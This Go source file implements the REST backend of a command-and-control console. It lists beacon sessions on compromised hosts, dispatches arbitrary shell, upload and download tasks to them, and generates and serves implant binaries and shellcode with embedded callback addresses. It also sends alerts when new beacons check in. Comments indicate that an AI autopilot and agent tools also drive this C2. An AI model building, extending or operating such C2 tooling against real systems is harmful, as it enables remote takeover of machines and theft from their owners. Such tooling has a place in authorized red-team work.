package server

// c2_api.go — C2 console REST (UI direct mode, reusing the c2client package to talk to goc2-server):
//   GET  /api/tools/c2/status              reachability + current config (token masked)
//   GET  /api/tools/c2/clients             beacon session list (passed through)
//   POST /api/tools/c2/exec                dispatch a command → returns task_id (frontend polls)
//   GET  /api/tools/c2/tasks?session_id=   task and result queries
//   GET  /api/tools/c2/listeners           listener list
// Same core as the agent tools c2_beacons/c2_exec.

import (
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/c2client"
)

func c2Client() *c2client.Client { return c2client.New(c2client.CurrentOrDefault()) }

// GET /api/tools/c2/status
func (s *Server) c2StatusAPI(w http.ResponseWriter, r *http.Request) {
	cfg := c2client.CurrentOrDefault()
	cli := c2Client()
	clients, err := cli.ListClients(r.Context(), nil)
	masked := ""
	if len(cfg.Token) > 6 {
		masked = cfg.Token[:6] + "…"
	} else if cfg.Token != "" {
		masked = "set"
	}
	writeJSON(w, 200, map[string]any{"data": map[string]any{
		"url": cfg.BaseURL, "token_masked": masked,
		"reachable": err == nil, "beacons": len(clients),
		"error": errString(err),
	}})
}

// GET /api/tools/c2/clients
func (s *Server) c2ClientsAPI(w http.ResponseWriter, r *http.Request) {
	clients, err := c2Client().ListClients(r.Context(), nil)
	if err != nil {
		writeC2Err(w, err)
		return
	}
	go s.c2CheckNewSessions(clients) // new beacon came online → DingTalk/Feishu push
	writeJSON(w, 200, map[string]any{"data": clients})
}

// POST /api/tools/c2/exec {session_id, cmd} → {task_id}
func (s *Server) c2ExecAPI(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID string `json:"session_id"`
		Cmd       string `json:"cmd"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	if strings.TrimSpace(b.SessionID) == "" || strings.TrimSpace(b.Cmd) == "" {
		writeErr(w, 400, "session_id and cmd are required")
		return
	}
	s.c2Audit(b.SessionID, "", "manual_exec", b.Cmd)

	taskID, err := c2Client().EnqueueTask(r.Context(), b.SessionID, "exec", map[string]any{"cmd": b.Cmd})
	if err != nil {
		writeErr(w, 502, "task dispatch failed: "+err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"data": map[string]any{"task_id": taskID}})
}

// GET /api/tools/c2/tasks?session_id=&task_id= — task list / single task result.
func (s *Server) c2TasksAPI(w http.ResponseWriter, r *http.Request) {
	sid := r.URL.Query().Get("session_id")
	if sid == "" {
		writeErr(w, 400, "session_id is required")
		return
	}
	params := url.Values{}
	if tid := r.URL.Query().Get("task_id"); tid != "" {
		params.Set("taskId", tid)
	}
	tasks, err := c2Client().ListTasks(r.Context(), sid, params)
	if err != nil {
		writeErr(w, 502, "query failed: "+err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"data": tasks})
}

// GET /api/tools/c2/listeners
func (s *Server) c2ListenersAPI(w http.ResponseWriter, r *http.Request) {
	listeners, err := c2Client().ListListeners(r.Context())
	if err != nil {
		writeC2Err(w, err)
		return
	}
	writeJSON(w, 200, map[string]any{"data": listeners})
}

// writeC2Err reports a goc2 failure with the right status. A missing token is a configuration
// gap (503 + a code the UI can act on), not a network fault: labelling it "unreachable" sent the
// operator hunting a dead teamserver when the fix was one field in Settings.
func writeC2Err(w http.ResponseWriter, err error) {
	if errors.Is(err, c2client.ErrNotConfigured) {
		writeJSON(w, http.StatusServiceUnavailable, map[string]any{
			"error": err.Error(),
			"code":  "c2_not_configured",
		})
		return
	}
	writeErr(w, 502, "goc2 unreachable: "+err.Error())
}

// c2PayloadFormats supported payload formats → file extension (aligned with goc2 /generate).
var c2PayloadFormats = map[string]string{
	"amd64_exe": "exe", "x86_exe": "exe", "amd64_exe_g": "exe",
	"amd64_dll": "dll", "linux_elf": "bin", "linux_elf_g": "bin",
	"linux_arm64": "bin", "darwin_amd64": "bin", "darwin_arm64": "bin",
	"shellcode": "bin",
}

// c2DownloadGet GET /api/tools/c2/download/{name} — direct payload download link.
// Enterprise browsers ignore the download attribute of blob URLs (the filename becomes a UUID) — a direct link lets the server
// send Content-Disposition and the browser handle the filename natively, which always works. Files come from evidence/c2-payload/
// written at generation time (by the generate endpoint) and expire automatically after 10 minutes (TTL cleanup).
func (s *Server) c2DownloadGet(w http.ResponseWriter, r *http.Request) {
	name := strings.TrimPrefix(r.PathValue("name"), "/")
	if name == "" || strings.Contains(name, "..") || strings.Contains(name, "/") {
		writeErr(w, 400, "bad name")
		return
	}
	p := filepath.Join(s.m.dir, "evidence", "c2-payload", name)
	st, err := os.Stat(p)
	if err != nil {
		writeErr(w, 404, "file not found or expired (10 minute TTL), please generate it again")
		return
	}
	// TTL: 10 minutes
	if time.Since(st.ModTime()) > 10*time.Minute {
		_ = os.Remove(p)
		writeErr(w, 410, "file expired (10 minute TTL), please generate it again")
		return
	}
	data, err := os.ReadFile(p)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s"`, name))
	_, _ = w.Write(data)
}

// saveC2Payload persists a generated artifact (for the direct download link).
func (s *Server) saveC2Payload(name string, data []byte) string {
	dir := filepath.Join(s.m.dir, "evidence", "c2-payload")
	_ = os.MkdirAll(dir, 0o755)
	_ = os.WriteFile(filepath.Join(dir, name), data, 0o600)
	return name
}

// POST /api/tools/c2/generate — CS/vshell style one-click payload: a real beacon binary with the
// connection parameters embedded at compile time, deployable straight after download (no longer just a config JSON to compile yourself).
func (s *Server) c2GenerateAPI(w http.ResponseWriter, r *http.Request) {
	var b struct {
		ListenerID any    `json:"listener_id"` // frontend may send a number or string
		Format     string `json:"format"`
		Server     string `json:"server"` // optional: callback address override (set a LAN/public address when deploying across segments)
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	// When server is absent, take it from the request Host (the IP the user reached the platform on — reachable from the physical host).
	// goc2 by default uses the request source IP (the FORANG server's Docker bridge 172.25.0.1) for the trailer,
	// which is unreachable from the physical host — it must be passed explicitly.
	if strings.TrimSpace(b.Server) == "" {
		if h := strings.SplitN(r.Host, ":", 2)[0]; h != "" && h != "0.0.0.0" {
			b.Server = h
		}
	}
	listenerID, ok := b.ListenerID.(string)
	if !ok {
		switch v := b.ListenerID.(type) {
		case float64:
			listenerID = strconv.FormatFloat(v, 'f', -1, 64)
		case json.Number:
			listenerID = v.String()
		case nil:
			listenerID = ""
		default:
			listenerID = fmt.Sprintf("%v", v)
		}
	}
	if strings.TrimSpace(listenerID) == "" {
		writeErr(w, 400, "listener_id is required")
		return
	}
	ext, ok := c2PayloadFormats[b.Format]
	if !ok {
		writeErr(w, 400, "invalid format (supported: amd64_exe/x86_exe/amd64_exe_g/amd64_dll/linux_elf/linux_elf_g/linux_arm64/darwin_amd64/darwin_arm64/shellcode)")
		return
	}
	raw, meta, err := c2Client().GeneratePayload(r.Context(), listenerID, b.Format, b.Server)
	if err != nil {
		writeErr(w, 502, "goc2 generation failed: "+err.Error())
		return
	}
	name, _ := meta["filename"].(string)
	if name == "" {
		short := strings.TrimPrefix(listenerID, "ls_")
		if len(short) > 8 {
			short = short[:8]
		}
		name = "agent_" + short + "." + ext
	}
	if srv, _ := meta["server"].(string); srv != "" {
		w.Header().Set("X-Agent-Server", srv) // frontend shows the embedded callback address
	}
	// Persist for the direct download link (fallback for enterprise browsers where the blob download attribute fails)
	_ = s.saveC2Payload(name, raw)
	w.Header().Set("X-Download-Url", "/api/tools/c2/download/"+name) // frontend direct link
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s"`, name))
	_, _ = w.Write(raw)
}

// PUT /api/tools/c2/clients/{id}/notes — session notes (CS notes).
func (s *Server) c2NotesAPI(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	if id == "" {
		writeErr(w, 400, "bad id")
		return
	}
	var b struct {
		Notes string `json:"notes"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	if err := c2Client().UpdateNotes(r.Context(), id, truncateStr(b.Notes, 500)); err != nil {
		writeErr(w, 502, "failed to update notes: "+err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

// POST /api/tools/c2/task — generic task dispatch (CS feature set): body {session_id, type, args}.
// type: exec / download / upload / sleep / custom; args are passed through to goc2 unchanged.
func (s *Server) c2TaskAPI(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID string         `json:"session_id"`
		Type      string         `json:"type"`
		Args      map[string]any `json:"args"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	if b.SessionID == "" || b.Type == "" {
		writeErr(w, 400, "session_id and type are required")
		return
	}
	payload, err := c2Client().Request(r.Context(), "POST",
		"/clients/"+b.SessionID+"/tasks", nil,
		map[string]any{"type": b.Type, "args": b.Args})
	if err != nil {
		writeErr(w, 502, "task dispatch failed: "+err.Error())
		return
	}
	// exec/network actions go into the attack graph (previously only the AI autopilot path was recorded — manual actions never entered the graph)
	if b.Type == "exec" {
		if c, _ := b.Args["cmd"].(string); strings.TrimSpace(c) != "" {
			s.c2GraphAction(b.SessionID, "action", "exec: "+truncateStr(c, 80), "(dispatched manually, see the interactive terminal/audit for output)", true)
		}
	}
	var id string
	if d, ok := payload["data"].(map[string]any); ok {
		id, _ = d["taskId"].(string)
	}
	writeJSON(w, 200, map[string]any{"data": map[string]any{"task_id": id}})
}

// DELETE /api/tools/c2/clients/{id} — remove a session (CS Remove).
func (s *Server) c2RemoveAPI(w http.ResponseWriter, r *http.Request) {
	id := r.PathValue("id")
	if id == "" {
		writeErr(w, 400, "bad id")
		return
	}
	if err := c2Client().DeleteClient(r.Context(), id); err != nil {
		writeErr(w, 502, "removal failed: "+err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}
